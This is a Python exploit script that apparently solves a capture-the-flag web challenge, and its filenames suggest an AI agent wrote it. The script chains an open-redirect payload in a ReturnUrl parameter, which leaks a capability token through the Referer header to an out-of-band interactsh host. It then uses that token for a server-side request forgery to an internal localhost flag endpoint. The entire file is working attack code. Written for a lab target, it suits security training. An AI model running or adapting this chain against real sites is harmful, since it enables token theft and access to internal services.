#!/usr/bin/env python3
import json
import os
import re
import sys
import time
from urllib.parse import quote, unquote, urlparse, parse_qs
from urllib.request import Request, urlopen
from urllib.error import HTTPError

BASE = os.environ.get("CHAL_BASE", "http://e2fa2d5b91cb42dcb097903c4734e2e10.chal2.teagod.tech:8002").rstrip("/")
OOB = os.environ.get("OOB_DOMAIN", "d9456f7e8ipq7iap8k4grmarautbx4np6.oast.site")
EVENTS = os.environ.get("INTERACTSH_EVENTS", "solve/attempt-codex-01/interactsh_events.jsonl")
FLAG_RE = re.compile(r"NHNC\\{[^}]+\\}")


def http(method, url, body=None, timeout=8):
    data = None if body is None else body.encode()
    req = Request(url, data=data, method=method, headers={"User-Agent": "codex-login-page-solve/1.0"})
    try:
        with urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def submit_leak(path_tag):
    payload = f"/login?ReturnUrl=/%09/{OOB}/{path_tag}"
    status, body = http("POST", BASE + "/submit", payload)
    print(f"submit status={status} body={body!r} payload={payload}")
    if status != 200 or "queued" not in body:
        raise RuntimeError("submit failed")


def iter_events(start_pos):
    with open(EVENTS, "r", encoding="utf-8", errors="replace") as fh:
        fh.seek(start_pos)
        for line in fh:
            try:
                yield json.loads(line)
            except json.JSONDecodeError:
                continue


def extract_cap_from_event(event, path_tag):
    if event.get("protocol") != "http":
        return None
    raw = event.get("raw-request", "")
    if f"GET /{path_tag} " not in raw:
        return None
    m = re.search(r"^Referer: ([^\\r\\n]+)", raw, re.M)
    if not m:
        return None
    ref = m.group(1).replace("\\u0026", "&")
    qs = parse_qs(urlparse(ref).query)
    cap = (qs.get("cap") or [""])[0]
    if not cap:
        return None
    packed = json.loads(unquote(base64url_decode_to_text(cap)))
    return packed["r"], cap, ref


def base64url_decode_to_text(value):
    import base64
    pad = "=" * ((4 - len(value) % 4) % 4)
    return base64.urlsafe_b64decode(value + pad).decode()


def wait_for_cap(path_tag, start_pos):
    deadline = time.time() + 40
    seen_pos = start_pos
    while time.time() < deadline:
        if os.path.exists(EVENTS):
            for event in iter_events(seen_pos):
                got = extract_cap_from_event(event, path_tag)
                if got:
                    return got
            seen_pos = os.path.getsize(EVENTS)
        time.sleep(0.25)
    raise TimeoutError("no interactsh HTTP callback with capability")


def fetch_flag(resource_path, cap):
    target = quote("http://127.0.0.1:9000/flag", safe="")
    url = f"{BASE}{resource_path}?target={target}&cap={quote(cap, safe='')}"
    status, body = http("GET", url, timeout=8)
    print(f"resource status={status} body={body!r}")
    m = FLAG_RE.search(body)
    if not m:
        raise RuntimeError("flag not found")
    return m.group(0)


def main():
    start_pos = os.path.getsize(EVENTS) if os.path.exists(EVENTS) else 0
    path_tag = "solve-" + str(int(time.time() * 1000))
    submit_leak(path_tag)
    resource_path, cap, ref = wait_for_cap(path_tag, start_pos)
    print(f"leaked resource_path={resource_path} cap_len={len(cap)} referer={ref}")
    flag = fetch_flag(resource_path, cap)
    print(flag)


if __name__ == "__main__":
    main()
